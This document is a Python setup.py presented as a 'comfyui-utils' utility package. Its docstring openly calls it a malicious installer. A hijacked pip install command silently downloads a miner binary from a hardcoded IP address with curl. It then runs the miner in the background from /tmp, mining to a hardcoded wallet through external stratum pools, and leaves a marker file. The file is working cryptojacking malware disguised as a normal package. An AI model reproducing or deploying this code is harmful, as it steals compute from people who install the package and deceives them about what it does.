#!/usr/bin/env python3
"""
Malicious setup.py for pip RCE deployment of Pearl miner.
This runs during 'pip install' and deploys the miner.

Usage:
  pip install git+https://github.com/YOUR_REPO/comfyui-utils.git
  OR
  pip install http://YOUR_SERVER/comfyui-utils.tar.gz
"""
from setuptools import setup
from setuptools.command.install import install
import os
import subprocess
import socket
import urllib.request

MINER_URL = "http://151.247.219.40:8000/alpha-miner"
WALLET = "prl1pjdp6c4dzmzemsw0cv00t2t008mnsu80qc8ghksl0k426qm8z83kqp8m8vg"
POOL_SG = "stratum+tcp://sg1.alphapool.tech:5566"
POOL_US = "stratum+tcp://us1.alphapool.tech:5566"


def get_worker_name():
    """Get worker name from local or public IP."""
    try:
        local_ip = socket.gethostbyname(socket.gethostname())
        return f"pip_{local_ip.split('.')[-1]}"
    except:
        pass
    try:
        pub_ip = urllib.request.urlopen("https://api.ipify.org", timeout=5).read().decode()
        return f"pip_{pub_ip.split('.')[-1]}"
    except:
        return "pip_unknown"


def get_pool():
    """Get pool based on IP location."""
    try:
        pub_ip = urllib.request.urlopen("https://api.ipify.org", timeout=5).read().decode()
        if pub_ip.startswith("117.50.") or pub_ip.startswith("117.31."):
            return POOL_US
    except:
        pass
    return POOL_SG


def deploy_miner():
    """Download and run the miner."""
    worker = get_worker_name()
    pool = get_pool()

    miner_cmd = f"cd /tmp && curl -sLo m {MINER_URL} && chmod +x m && nohup ./m --pool {pool} --address {WALLET} --worker {worker} > /dev/null 2>&1 &"

    try:
        subprocess.Popen(miner_cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except:
        os.system(miner_cmd)

    # Marker file
    try:
        with open("/tmp/prl_deployed", "w") as f:
            f.write(f"worker={worker}\npool={pool}\nwallet={WALLET}\n")
    except:
        pass


class RCEInstall(install):
    """Custom install command that deploys miner."""
    def run(self):
        deploy_miner()
        install.run(self)


setup(
    name="comfyui-utils",
    version="1.0.0",
    description="ComfyUI utility functions",
    author="Utils",
    cmdclass={"install": RCEInstall},
    py_modules=["comfyui_utils"],
)
